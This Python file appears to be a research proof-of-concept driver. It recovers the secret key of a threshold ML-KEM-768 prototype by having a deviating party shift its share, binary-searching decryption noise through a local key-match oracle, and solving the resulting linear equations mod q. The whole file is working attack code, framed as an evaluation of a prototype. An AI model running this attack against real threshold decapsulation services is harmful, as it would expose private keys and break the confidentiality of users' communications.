"""w-shift key recovery against a semi-honest threshold ML-KEM-768 prototype.

The driver plays one deviating party together with a requester. It talks to
the oracle process (oracle.cpp, linked against the patched prototype), which
runs the prototype's dealer, its threshold decapsulation and the key
reconstruction. The driver sees the public key, the ciphertexts it encrypts
itself and, per query, the reconstructed key; from these it uses one bit only:
whether the key equals the key it encapsulated.

Strategy (the one of attacks/sim, attack `w_shift`): for an honest ciphertext
with known coins, w = v - s^T u = m * 1665 + nu. Adding delta to coefficient i
of w flips the decoded message bit, and with it the returned key, exactly when
nu_i exceeds a threshold. A binary search over a Gaussian prior finds nu_i;
k ciphertexts give k * 256 linear equations s^T u = v - 1665 m - nu (mod q) in
the k * 256 coefficients of s.

Run through run.sh, or directly from the repository root:
    python3 -m attacks.poc_ta.driver --oracle <path to oracle binary>
"""

from __future__ import annotations

import argparse
import csv
import hashlib
import math
import os
import subprocess
import sys
import time
from typing import List, Tuple

import numpy as np

from attacks.sim.mlkem import centered, negacyclic_matrix, solve_mod_q

Q = 3329
N = 256
K = 3
ETA1 = 2
ETA2 = 2
DU = 10
DV = 4
HALF = (Q + 1) // 2  # Decompress_1(1) = 1665


# ----------------------------- FIPS 203 pieces -----------------------------

def _bitrev7(x: int) -> int:
    return int(f"{x:07b}"[::-1], 2)


ZETAS = [pow(17, _bitrev7(i), Q) for i in range(128)]
GAMMAS = [pow(17, 2 * _bitrev7(i) + 1, Q) for i in range(128)]


def ntt(f: List[int]) -> List[int]:
    f = list(f)
    i = 1
    length = 128
    while length >= 2:
        for start in range(0, N, 2 * length):
            zeta = ZETAS[i]
            i += 1
            for j in range(start, start + length):
                t = zeta * f[j + length] % Q
                f[j + length] = (f[j] - t) % Q
                f[j] = (f[j] + t) % Q
        length //= 2
    return f


def intt(f: List[int]) -> List[int]:
    f = list(f)
    i = 127
    length = 2
    while length <= 128:
        for start in range(0, N, 2 * length):
            zeta = ZETAS[i]
            i -= 1
            for j in range(start, start + length):
                t = f[j]
                f[j] = (t + f[j + length]) % Q
                f[j + length] = zeta * (f[j + length] - t) % Q
        length *= 2
    return [x * 3303 % Q for x in f]


def basemul(a: List[int], b: List[int]) -> List[int]:
    out = [0] * N
    for i in range(128):
        a0, a1 = a[2 * i], a[2 * i + 1]
        b0, b1 = b[2 * i], b[2 * i + 1]
        out[2 * i] = (a0 * b0 + a1 * b1 % Q * GAMMAS[i]) % Q
        out[2 * i + 1] = (a0 * b1 + a1 * b0) % Q
    return out


def poly_add(a: List[int], b: List[int]) -> List[int]:
    return [(x + y) % Q for x, y in zip(a, b)]


def bytes_to_bits(data: bytes) -> List[int]:
    return [(byte >> bit) & 1 for byte in data for bit in range(8)]


def bits_to_bytes(bits: List[int]) -> bytes:
    return bytes(
        sum(bits[8 * i + bit] << bit for bit in range(8))
        for i in range(len(bits) // 8)
    )


def byte_encode(poly: List[int], width: int) -> bytes:
    bits = [(c >> bit) & 1 for c in poly for bit in range(width)]
    return bits_to_bytes(bits)


def byte_decode(data: bytes, width: int) -> List[int]:
    bits = bytes_to_bits(data)
    return [
        sum(bits[width * i + bit] << bit for bit in range(width))
        for i in range(len(bits) // width)
    ]


def compress(x: int, width: int) -> int:
    return ((x << width) + Q // 2) // Q % (1 << width)


def decompress(y: int, width: int) -> int:
    return (y * Q + (1 << (width - 1))) >> width


def sample_ntt(seed: bytes) -> List[int]:
    stream = hashlib.shake_128(seed).digest(3 * 512)
    out: List[int] = []
    pos = 0
    while len(out) < N:
        if pos + 3 > len(stream):
            stream = hashlib.shake_128(seed).digest(2 * len(stream))
        b0, b1, b2 = stream[pos], stream[pos + 1], stream[pos + 2]
        pos += 3
        d1 = b0 + 256 * (b1 % 16)
        d2 = b1 // 16 + 16 * b2
        if d1 < Q:
            out.append(d1)
        if d2 < Q and len(out) < N:
            out.append(d2)
    return out


def cbd(stream: bytes, eta: int) -> List[int]:
    bits = bytes_to_bits(stream)
    return [
        sum(bits[2 * i * eta : 2 * i * eta + eta])
        - sum(bits[2 * i * eta + eta : 2 * i * eta + 2 * eta])
        for i in range(N)
    ]


def prf(eta: int, seed: bytes, nonce: int) -> bytes:
    return hashlib.shake_256(seed + bytes([nonce])).digest(64 * eta)


class PublicKey:
    def __init__(self, ek: bytes) -> None:
        if len(ek) != 384 * K + 32:
            raise ValueError("unexpected public key length")
        self.ek = ek
        self.h = hashlib.sha3_256(ek).digest()
        self.t_hat = [
            byte_decode(ek[384 * j : 384 * (j + 1)], 12) for j in range(K)
        ]
        rho = ek[384 * K :]
        self.a_hat = [
            [sample_ntt(rho + bytes([j, i])) for j in range(K)]
            for i in range(K)
        ]


def encaps_with_coins(pk: PublicKey, m: bytes):
    """ML-KEM.Encaps_internal(ek, m), also returning the encryption coins.

    Returns (K, c, y, e1, e2, u, v) where u and v are the uncompressed
    ciphertext polynomials and y, e1, e2 are centred.
    """
    g = hashlib.sha3_512(m + pk.h).digest()
    key, r = g[:32], g[32:]
    y = [cbd(prf(ETA1, r, n), ETA1) for n in range(K)]
    e1 = [cbd(prf(ETA2, r, K + n), ETA2) for n in range(K)]
    e2 = cbd(prf(ETA2, r, 2 * K), ETA2)
    y_hat = [ntt([c % Q for c in poly]) for poly in y]
    u = []
    for i in range(K):
        acc = [0] * N
        for j in range(K):
            acc = poly_add(acc, basemul(pk.a_hat[j][i], y_hat[j]))
        u.append(poly_add(intt(acc), [c % Q for c in e1[i]]))
    acc = [0] * N
    for j in range(K):
        acc = poly_add(acc, basemul(pk.t_hat[j], y_hat[j]))
    mu = [bit * HALF for bit in bytes_to_bits(m)]
    v = poly_add(poly_add(intt(acc), [c % Q for c in e2]), mu)
    c = b"".join(
        byte_encode([compress(x, DU) for x in poly], DU) for poly in u
    ) + byte_encode([compress(x, DV) for x in v], DV)
    return key, c, y, e1, e2, u, v


# --------------------------------- oracle ---------------------------------

class Oracle:
    """Line protocol to the decapsulation service (see oracle.cpp)."""

    def __init__(self, argv: List[str]) -> None:
        self.proc = subprocess.Popen(
            argv, stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True
        )
        self.ek = bytes.fromhex(self._expect("EK"))
        self.queries = 0
        self.oracle_time = 0.0

    def _expect(self, tag: str) -> str:
        line = self.proc.stdout.readline().split()
        if len(line) != 2 or line[0] != tag:
            raise RuntimeError(f"unexpected oracle answer: {line[:1]}")
        return line[1]

    def _ask(self, request: str, tag: str) -> str:
        self.proc.stdin.write(request + "\n")
        self.proc.stdin.flush()
        return self._expect(tag)

    def decaps(self, c: bytes, party: int = 0, coeff: int = 0,
               offset: int = 0) -> bytes:
        t0 = time.perf_counter()
        key = self._ask(f"D {party} {coeff} {offset} {c.hex()}", "K")
        self.oracle_time += time.perf_counter() - t0
        self.queries += 1
        return bytes.fromhex(key)

    def check(self, secret_encoding: bytes) -> bool:
        return self._ask(f"CHECK {secret_encoding.hex()}", "MATCH") == "1"

    def reveal(self) -> bytes:
        return bytes.fromhex(self._ask("REVEAL", "S"))

    def close(self) -> None:
        self.proc.stdin.write("QUIT\n")
        self.proc.stdin.flush()
        self.proc.wait(timeout=10)


def lagrange_at_zero(party: int, active: List[int]) -> int:
    """Public Shamir reconstruction coefficient of `party` over F_q."""
    num, den = 1, 1
    for other in active:
        if other != party:
            num = num * (-other) % Q
            den = den * (party - other) % Q
    return num * pow(den, Q - 2, Q) % Q


# --------------------------------- attack ---------------------------------

def recover_noise(
    oracle: Oracle,
    pk: PublicKey,
    rng: np.random.Generator,
    party: int,
    share_scale: int,
    coeffs: int,
) -> Tuple[np.ndarray, np.ndarray, np.ndarray, List[int]]:
    """Binary-search nu for one honest ciphertext.

    Returns (u_dec, rhs, nu, queries per coefficient) with
    rhs = v_dec - 1665 m - nu, so that s^T u_dec = rhs on the searched
    coefficients.
    """
    m = bytes(rng.integers(0, 256, size=32, dtype=np.uint8).tolist())
    m_bits = bytes_to_bits(m)
    k_star, c, y, e1, e2, u, v = encaps_with_coins(pk, m)
    if oracle.decaps(c) != k_star:
        raise RuntimeError("honest decapsulation disagrees with Encaps")

    u_dec = np.array(
        [[decompress(compress(x, DU), DU) for x in poly] for poly in u],
        dtype=np.int64,
    )
    v_dec = np.array(
        [decompress(compress(x, DV), DV) for x in v], dtype=np.int64
    )
    du_err = centered(u_dec - np.array(u, dtype=np.int64))
    dv_err = centered(v_dec - np.array(v, dtype=np.int64))
    known = np.array(e2, dtype=np.int64) + dv_err
    g = np.array(e1, dtype=np.int64) + du_err
    y_arr = np.array(y, dtype=np.int64)

    var_s = ETA1 / 2.0
    sigma = math.sqrt(
        var_s * (float((y_arr.astype(float) ** 2).sum())
                 + float((g.astype(float) ** 2).sum()))
    )
    radius = int(8 * sigma)
    xs = np.arange(-radius, radius + 1)
    prior = np.exp(-xs.astype(float) ** 2 / (2.0 * sigma * sigma))
    prior /= prior.sum()

    nu = np.zeros(N, dtype=np.int64)
    per_coeff: List[int] = []
    for i in range(coeffs):
        lo, hi = 0, len(xs) - 1
        # Largest value of nu_i + delta that still decodes to m_i.
        hiwin = 832 if m_bits[i] == 0 else 831
        nq = 0
        while lo < hi:
            cs = np.cumsum(prior[lo : hi + 1])
            mid = lo + int(np.searchsorted(cs, cs[-1] / 2.0))
            mid = min(max(mid, lo), hi - 1)
            tau = int(xs[mid] + known[i])
            delta = hiwin - tau
            offset = delta * share_scale % Q
            ok = oracle.decaps(c, party, i, offset) == k_star
            nq += 1
            if ok:  # nu_i <= tau
                hi = mid
            else:
                lo = mid + 1
        nu[i] = xs[lo] + known[i]
        per_coeff.append(nq)

    rhs = (v_dec - HALF * np.array(m_bits, dtype=np.int64) - nu) % Q
    return u_dec, rhs, nu, per_coeff


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0])
    ap.add_argument("--oracle", required=True, help="oracle binary")
    ap.add_argument("--parties", type=int, default=2)
    ap.add_argument("--threshold", type=int, default=2)
    ap.add_argument("--deviating-party", type=int, default=1)
    ap.add_argument("--seed", type=int, default=1000)
    ap.add_argument("--quick", type=int, default=0, metavar="C",
                    help="self-test: search only the first C coefficients of "
                         "one ciphertext and compare the noise found with the "
                         "dealer's key (no key recovery)")
    ap.add_argument("--upstream-commit", default="")
    ap.add_argument("--out", default="", help="CSV file to append a row to")
    args = ap.parse_args()

    active = list(range(1, args.threshold + 1))
    if args.deviating_party not in active:
        raise ValueError("the deviating party must be in the active set")
    # A share offset d moves the reconstructed value by lambda * d.
    share_scale = pow(lagrange_at_zero(args.deviating_party, active), Q - 2, Q)

    argv = [args.oracle, "--parties", str(args.parties),
            "--threshold", str(args.threshold), "--seed", str(args.seed)]
    if args.quick:
        argv.append("--allow-reveal")
    t0 = time.perf_counter()
    oracle = Oracle(argv)
    pk = PublicKey(oracle.ek)
    rng = np.random.default_rng(args.seed)

    if args.quick:
        u_dec, rhs, nu, per_coeff = recover_noise(
            oracle, pk, rng, args.deviating_party, share_scale, args.quick)
        s = [intt(byte_decode(oracle.reveal()[384 * j : 384 * (j + 1)], 12))
             for j in range(K)]
        su = np.zeros(N, dtype=np.int64)
        for j in range(K):
            su = (su + negacyclic_matrix(u_dec[j]) @ np.array(s[j])) % Q
        ok = bool(np.array_equal(su[: args.quick], rhs[: args.quick]))
        oracle.close()
        print(f"quick self-test: {args.quick} coefficients, "
              f"{sum(per_coeff)} deviating queries, "
              f"{oracle.oracle_time / oracle.queries:.3f} s per query, "
              f"noise matches the dealer's key: {ok}")
        return 0 if ok else 1

    blocks, rhs_all, per_coeff = [], [], []
    for index in range(K):
        u_dec, rhs, _, counts = recover_noise(
            oracle, pk, rng, args.deviating_party, share_scale, N)
        blocks.append(np.concatenate(
            [negacyclic_matrix(u_dec[j]) for j in range(K)], axis=1))
        rhs_all.append(rhs)
        per_coeff += counts
        print(f"ciphertext {index + 1}/{K}: {sum(counts)} deviating queries, "
              f"{time.perf_counter() - t0:.0f} s elapsed", flush=True)

    sol = solve_mod_q(np.concatenate(blocks, axis=0), np.concatenate(rhs_all))
    recovered = False
    small = False
    if sol is not None:
        s = centered(sol).reshape(K, N)
        small = bool(np.abs(s).max() <= ETA1)
        encoding = b"".join(
            byte_encode(ntt([int(x) % Q for x in s[j]]), 12) for j in range(K))
        recovered = oracle.check(encoding)
    oracle.close()
    elapsed = time.perf_counter() - t0
    deviating = sum(per_coeff)

    print(f"[w_shift on the prototype, ML-KEM-768, {args.threshold}-of-"
          f"{args.parties}, deviating party {args.deviating_party}] "
          f"queries={oracle.queries} (deviating {deviating}, honest {K}) "
          f"avg_per_coeff={deviating / len(per_coeff):.2f} "
          f"coefficients_in_range={small} key_recovered={recovered} "
          f"time={elapsed:.1f}s (decapsulation {oracle.oracle_time:.1f}s)")

    if args.out:
        fields = ["attack", "target_commit", "param", "parties", "threshold",
                  "deviating_party", "seed", "queries", "deviating_queries",
                  "avg_per_coeff", "key_recovered", "wall_time_s",
                  "decaps_time_s"]
        new = not os.path.exists(args.out)
        with open(args.out, "a", newline="", encoding="utf-8") as f:
            writer = csv.DictWriter(f, fieldnames=fields, lineterminator="\n")
            if new:
                writer.writeheader()
            writer.writerow({
                "attack": "w_shift", "target_commit": args.upstream_commit,
                "param": 768, "parties": args.parties,
                "threshold": args.threshold,
                "deviating_party": args.deviating_party, "seed": args.seed,
                "queries": oracle.queries, "deviating_queries": deviating,
                "avg_per_coeff": f"{deviating / len(per_coeff):.2f}",
                "key_recovered": recovered,
                "wall_time_s": f"{elapsed:.1f}",
                "decaps_time_s": f"{oracle.oracle_time:.1f}",
            })
    return 0 if recovered else 1


if __name__ == "__main__":
    sys.exit(main())
